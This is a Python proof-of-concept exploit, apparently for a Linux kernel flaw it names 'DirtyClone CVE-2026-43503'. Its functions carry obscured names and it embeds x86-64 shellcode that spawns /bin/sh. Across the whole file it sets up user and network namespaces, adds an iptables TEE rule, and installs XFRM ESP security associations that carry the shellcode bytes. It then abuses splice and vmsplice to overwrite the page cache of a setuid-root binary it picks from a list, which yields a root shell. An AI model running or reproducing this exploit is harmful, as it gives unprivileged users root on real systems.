#!/usr/bin/env python3
import argparse
import ctypes
import ctypes.util
import fcntl
import os
import shutil
import socket
import stat
import struct
import subprocess
import sys
import time

UDP_ENCAP = 100
UDP_ENCAP_ESPINUDP = 2
SOL_UDP = 17

ENC_PORT = 4500
SEQ_VAL = 200
REPLAY_SEQ = 100
PATCH_OFFSET = 0
PAYLOAD_LEN = 192
ENTRY_OFFSET = 0x78
TEE_GATEWAY = "10.99.0.2"

SPLICE_F_MOVE = 1
SYS_SPLICE = 275
SYS_VMSPLICE = 278

IFF_UP = 0x1
IFF_RUNNING = 0x40
SIOCGIFFLAGS = 0x8913
SIOCSIFFLAGS = 0x8914

NLMSG_ERROR = 0x2
NLM_F_REQUEST = 0x0001
NLM_F_ACK = 0x0004

XFRM_MSG_NEWSA = 0x10
XFRMA_ALG_AUTH_TRUNC = 20
XFRMA_ALG_CRYPT = 2
XFRMA_ENCAP = 4
XFRMA_REPLAY_ESN_VAL = 23

XFRM_STATE_ESN = 128
XFRM_MODE_TRANSPORT = 0
NETLINK_XFRM = 6
AF_NETLINK = 16

SUID_DIRS = (
    "/usr/bin",
    "/bin",
    "/usr/sbin",
    "/sbin",
    "/usr/local/bin",
    "/usr/local/sbin",
)

SHELL_ELF = bytes([
    0x7F, 0x45, 0x4C, 0x46, 0x02, 0x01, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x02, 0x00, 0x3E, 0x00, 0x01, 0x00, 0x00, 0x00, 0x78, 0x00, 0x40, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x40, 0x00, 0x38, 0x00,
    0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x05, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x40, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00, 0xB8, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xB8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x10, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x31, 0xFF, 0x31, 0xF6, 0x31, 0xC0,
    0xB0, 0x6A, 0x0F, 0x05, 0xB0, 0x69, 0x0F, 0x05, 0xB0, 0x74, 0x0F, 0x05, 0x6A, 0x00,
    0x48, 0x8D, 0x05, 0x12, 0x00, 0x00, 0x00, 0x50, 0x48, 0x89, 0xE2, 0x48, 0x8D, 0x3D,
    0x12, 0x00, 0x00, 0x00, 0x31, 0xF6, 0x6A, 0x3B, 0x58, 0x0F, 0x05, 0x54, 0x45, 0x52,
    0x4D, 0x3D, 0x78, 0x74, 0x65, 0x72, 0x6D, 0x00, 0x2F, 0x62, 0x69, 0x6E, 0x2F, 0x73,
    0x68, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
])

libc = ctypes.CDLL(ctypes.util.find_library("c"), use_errno=True)
libc.syscall.restype = ctypes.c_long


def one(name):
    err = ctypes.get_errno()
    return OSError(err, f"{name}: {os.strerror(err)}")


def two(fd_in, off_in, fd_out, off_out, length, flags):
    r = libc.syscall(
        ctypes.c_long(SYS_SPLICE),
        ctypes.c_int(fd_in),
        off_in,
        ctypes.c_int(fd_out),
        off_out,
        ctypes.c_size_t(length),
        ctypes.c_uint(flags),
    )
    if r < 0:
        raise one("splice")
    return int(r)


def three(fd, data, flags):
    buf = ctypes.create_string_buffer(data, len(data))
    iov = struct.pack("<QQ", ctypes.cast(buf, ctypes.c_void_p).value, len(data))
    r = libc.syscall(
        ctypes.c_long(SYS_VMSPLICE),
        ctypes.c_int(fd),
        ctypes.c_char_p(iov),
        ctypes.c_size_t(1),
        ctypes.c_uint(flags),
    )
    if r < 0:
        raise one("vmsplice")
    return int(r)


def four(verbose, msg):
    if verbose:
        print(f"[dc] {msg}", file=sys.stderr)


def five(path, value):
    try:
        with open(path, "w") as fh:
            fh.write(value)
        return True
    except OSError:
        return False


def six(verbose, cmd):
    rc = subprocess.run(
        cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    ).returncode
    four(verbose, f"cmd: {cmd} -> {rc}")
    return rc


def seven(candidates):
    for path in candidates:
        if os.path.sep in path:
            if os.path.isfile(path) and os.access(path, os.X_OK):
                return path
        else:
            found = subprocess.run(
                ["sh", "-lc", f"command -v {path}"],
                stdout=subprocess.PIPE,
                stderr=subprocess.DEVNULL,
                text=True,
            )
            if found.returncode == 0:
                value = found.stdout.strip().splitlines()
                if value:
                    return value[0]
    return None


def eight(verbose):
    real_uid = os.getuid()
    real_gid = os.getgid()
    if libc.unshare(0x10000000 | 0x40000000) != 0:
        raise one("unshare")
    if not five("/proc/self/setgroups", "deny"):
        raise RuntimeError("setgroups failed")
    if not five("/proc/self/uid_map", f"0 {real_uid} 1"):
        raise RuntimeError("uid_map failed")
    if not five("/proc/self/gid_map", f"0 {real_gid} 1"):
        raise RuntimeError("gid_map failed")

    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        ifreq = struct.pack("16sH", b"lo".ljust(16, b"\x00"), 0)
        res = fcntl.ioctl(s.fileno(), SIOCGIFFLAGS, ifreq)
        flags = struct.unpack("16sH", res)[1]
        flags |= IFF_UP | IFF_RUNNING
        fcntl.ioctl(
            s.fileno(),
            SIOCSIFFLAGS,
            struct.pack("16sH", b"lo".ljust(16, b"\x00"), flags),
        )
    finally:
        s.close()
    four(verbose, "userns/netns ready")


def nine(verbose):
    if os.environ.get("DIRTYCLONE_NO_TEE"):
        four(verbose, "TEE step skipped (DIRTYCLONE_NO_TEE set)")
        return True

    ip = seven(["/usr/sbin/ip", "/sbin/ip", "/usr/bin/ip", "ip"])
    ipt = seven([
        "/usr/sbin/iptables-legacy",
        "/sbin/iptables-legacy",
        "/usr/local/bin/iptables-legacy",
        "iptables-legacy",
        "/usr/sbin/iptables",
        "/sbin/iptables",
        "iptables",
    ])
    if not ipt:
        four(verbose, "iptables/iptables-legacy not found")
        return False
    four(verbose, f"using iptables: {ipt}")

    if ip:
        six(verbose, f"{ip} addr add {TEE_GATEWAY}/32 dev lo 2>/dev/null")
        six(verbose, f"{ip} route add {TEE_GATEWAY}/32 dev lo 2>/dev/null")

    rc = six(
        verbose,
        f"{ipt} -t mangle -A OUTPUT -p udp --dport {ENC_PORT} "
        f"-j TEE --gateway {TEE_GATEWAY}",
    )
    if rc != 0:
        four(verbose, "failed to install TEE rule (xt_TEE loaded?)")
        return False
    return True


def ten(n):
    return (n + 3) & ~3


def eleven(n):
    return (n + 3) & ~3


def twelve(msg, rtype, data):
    nlh_len = struct.unpack_from("I", msg, 0)[0]
    start = ten(nlh_len)
    rta_hdr = struct.pack("HH", 4 + len(data), rtype)
    attr = rta_hdr + data
    pad = eleven(len(attr)) - len(attr)
    msg.extend(attr + (b"\x00" * pad))
    struct.pack_into("I", msg, 0, ten(nlh_len) + eleven(len(attr)))


def thirteen(ip_text):
    packed = socket.inet_aton(ip_text)
    return packed + b"\x00" * 12


def fourteen(spi, patch_seqhi):
    sk = socket.socket(AF_NETLINK, socket.SOCK_RAW, NETLINK_XFRM)
    try:
        sk.bind((0, 0))

        xs = bytearray(224)
        xs[0:56] = b"\x00" * 56
        xs[56:72] = thirteen("127.0.0.1")
        struct.pack_into("!I", xs, 72, spi)
        struct.pack_into("B", xs, 76, socket.IPPROTO_ESP)
        xs[80:96] = thirteen("127.0.0.1")

        for off in (96, 104, 112, 120):
            struct.pack_into("Q", xs, off, 0xFFFFFFFFFFFFFFFF)

        struct.pack_into("H", xs, 212, socket.AF_INET)
        struct.pack_into("B", xs, 214, XFRM_MODE_TRANSPORT)
        struct.pack_into("B", xs, 215, 0)
        struct.pack_into("B", xs, 216, XFRM_STATE_ESN)
        struct.pack_into("I", xs, 208, 0x1234)

        sel = 0
        xs[sel + 0:sel + 16] = thirteen("127.0.0.1")
        xs[sel + 16:sel + 32] = thirteen("127.0.0.1")
        struct.pack_into("H", xs, sel + 32, 0)
        struct.pack_into("H", xs, sel + 36, 0)
        struct.pack_into("H", xs, sel + 40, socket.AF_INET)
        struct.pack_into("B", xs, sel + 42, 32)
        struct.pack_into("B", xs, sel + 43, 32)

        msg = bytearray(16 + 224)
        struct.pack_into(
            "IHHII",
            msg,
            0,
            16 + 224,
            XFRM_MSG_NEWSA,
            NLM_F_REQUEST | NLM_F_ACK,
            1,
            os.getpid(),
        )
        msg[16:] = xs
        del msg[16 + 224:]

        alg_auth = bytearray(72 + 32)
        struct.pack_into("64s", alg_auth, 0, b"hmac(sha256)")
        struct.pack_into("I", alg_auth, 64, 32 * 8)
        struct.pack_into("I", alg_auth, 68, 128)
        alg_auth[72:] = b"\xAA" * 32
        twelve(msg, XFRMA_ALG_AUTH_TRUNC, bytes(alg_auth))

        alg_crypt = bytearray(68 + 16)
        struct.pack_into("64s", alg_crypt, 0, b"cbc(aes)")
        struct.pack_into("I", alg_crypt, 64, 16 * 8)
        alg_crypt[68:] = b"\xBB" * 16
        twelve(msg, XFRMA_ALG_CRYPT, bytes(alg_crypt))

        encap = (
            struct.pack("<H", UDP_ENCAP_ESPINUDP)
            + struct.pack("!HH", ENC_PORT, ENC_PORT)
            + struct.pack("<H", 0)
            + b"\x00" * 16
        )
        twelve(msg, XFRMA_ENCAP, encap)

        esn = struct.pack("IIIIII", 1, 0, REPLAY_SEQ, 0, patch_seqhi, 32)
        esn += struct.pack("I", 0)
        twelve(msg, XFRMA_REPLAY_ESN_VAL, esn)

        sk.send(bytes(msg))
        resp = sk.recv(4096)
        nlh_type, = struct.unpack_from("H", resp, 4)
        if nlh_type == NLMSG_ERROR:
            err_code, = struct.unpack_from("i", resp, 16)
            if err_code != 0:
                return False
        return True
    except OSError:
        return False
    finally:
        sk.close()


def fifteen(path, offset, spi, verbose=False):
    sk_recv = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sk_send = None
    file_fd = None
    p_r = p_w = None
    try:
        sk_recv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sk_recv.bind(("127.0.0.1", ENC_PORT))
        sk_recv.setsockopt(SOL_UDP, UDP_ENCAP, UDP_ENCAP_ESPINUDP)

        sk_send = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sk_send.connect(("127.0.0.1", ENC_PORT))

        file_fd = os.open(path, os.O_RDONLY)
        p_r, p_w = os.pipe()

        hdr = struct.pack("!II", spi, SEQ_VAL) + (b"\xCC" * 16)
        if three(p_w, hdr, 0) != len(hdr):
            return False

        off = ctypes.c_longlong(offset)
        if two(file_fd, ctypes.byref(off), p_w, None, 16, SPLICE_F_MOVE) != 16:
            return False

        n = two(p_r, None, sk_send.fileno(), None, 24 + 16, SPLICE_F_MOVE)
        time.sleep(0.15)
        return n == 40
    except OSError as e:
        four(verbose, f"do_one_write failed: {e}")
        return False
    finally:
        for fd in (file_fd, p_r, p_w):
            if fd is not None:
                try:
                    os.close(fd)
                except OSError:
                    pass
        if sk_send is not None:
            sk_send.close()
        sk_recv.close()


def sixteen(path, offset, want):
    try:
        with open(path, "rb") as fh:
            fh.seek(offset)
            b = fh.read(1)
        return len(b) == 1 and b[0] == want
    except OSError:
        return False


def seventeen(target, verbose=False):
    eight(verbose)
    if not nine(verbose):
        return False
    time.sleep(0.1)

    for i in range(PAYLOAD_LEN // 4):
        spi = 0xDEADBE10 + i
        seqhi = (
            (SHELL_ELF[i * 4 + 0] << 24)
            | (SHELL_ELF[i * 4 + 1] << 16)
            | (SHELL_ELF[i * 4 + 2] << 8)
            | (SHELL_ELF[i * 4 + 3])
        )
        if not fourteen(spi, seqhi):
            four(verbose, f"add_xfrm_sa #{i} failed")
            return False
    four(verbose, f"installed {PAYLOAD_LEN // 4} xfrm SAs")

    for i in range(PAYLOAD_LEN // 4):
        spi = 0xDEADBE10 + i
        off = PATCH_OFFSET + i * 4
        if not fifteen(target, off, spi, verbose):
            four(verbose, f"do_one_write #{i} at off=0x{off:x} failed")
            return False
    four(verbose, f"wrote {PAYLOAD_LEN} bytes to {target} starting at 0x{PATCH_OFFSET:x}")
    return True


def eighteen():
    found = []
    seen = set()
    for root in SUID_DIRS:
        try:
            with os.scandir(root) as entries:
                for entry in entries:
                    try:
                        st = entry.stat(follow_symlinks=False)
                    except OSError:
                        continue
                    if not (stat.S_ISREG(st.st_mode) and (st.st_mode & stat.S_ISUID)
                            and st.st_uid == 0 and os.access(entry.path, os.R_OK)):
                        continue
                    ident = (st.st_dev, st.st_ino)
                    if ident not in seen:
                        seen.add(ident)
                        found.append(entry.path)
        except OSError:
            continue

    found.sort()
    if not found:
        return None

    print("[*] suid-root binaries:", file=sys.stderr, flush=True)
    for i, path in enumerate(found, 1):
        print(f"  [{i}] {path}", file=sys.stderr, flush=True)
    sys.stderr.write("choose target: ")
    sys.stderr.flush()
    try:
        choice = int(sys.stdin.readline().strip())
    except (EOFError, ValueError):
        return None
    if choice < 1 or choice > len(found):
        print("[-] invalid choice", file=sys.stderr, flush=True)
        return None
    return found[choice - 1]


def nineteen(target):
    name = os.path.basename(target)
    backup = f"/tmp/.backup_{name}_{os.getpid()}"
    shutil.copyfile(target, backup)
    print(f"[+] backup: {backup}", file=sys.stderr, flush=True)
    return backup


def main(argv=None):
    parser = argparse.ArgumentParser(prog="poc.py", add_help=True)
    parser.add_argument("target", nargs="?", help="setuid-root target binary")
    parser.add_argument("-v", "--verbose", action="store_true")
    parser.add_argument("-x", "--exec", action="store_true", dest="do_exec")
    args = parser.parse_args(argv)

    verbose = args.verbose or os.environ.get("DIRTYCLONE_VERBOSE") is not None
    target = args.target

    if os.getuid() == 0:
        os.execlp("/bin/sh", "sh")
        return 1

    if not target:
        target = eighteen()
    if not target:
        print("[-] no suid-root target found", file=sys.stderr)
        return 1
    nineteen(target)

    print("[*] DirtyClone CVE-2026-43503")
    print(f"[*] uid={os.getuid()} euid={os.geteuid()} target={target}")

    pid = os.fork()
    if pid == 0:
        try:
            ok = seventeen(target, verbose)
        except Exception as e:
            four(verbose, f"corruption stage error: {e}")
            os._exit(2)
        os._exit(0 if ok else 2)

    _, status = os.waitpid(pid, 0)
    if not os.WIFEXITED(status) or os.WEXITSTATUS(status) != 0:
        four(verbose, f"corruption stage failed (status=0x{status:x})")
        print("[-] failed: corruption stage", file=sys.stderr)
        return 1

    if not sixteen(target, ENTRY_OFFSET, 0x31) or not sixteen(target, ENTRY_OFFSET + 1, 0xFF):
        four(verbose, "post-write verify failed (target unchanged)")
        print("[-] failed: page cache not modified", file=sys.stderr)
        return 1

    print(f"[+] {target} page cache patched successfully!")
    if args.do_exec:
        print("[*] executing target (root shell)...")
        name = os.path.basename(target)
        print(
            f"\n=== RESTORE: cp /tmp/.backup_{name}_{os.getpid()} {target} "
            f"&& chmod u+s {target} ===\n",
            file=sys.stderr,
            flush=True,
        )
        os.execl(target, target)
        print("execl failed", file=sys.stderr)
        return 1

    print(f"[*] now run: {target}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
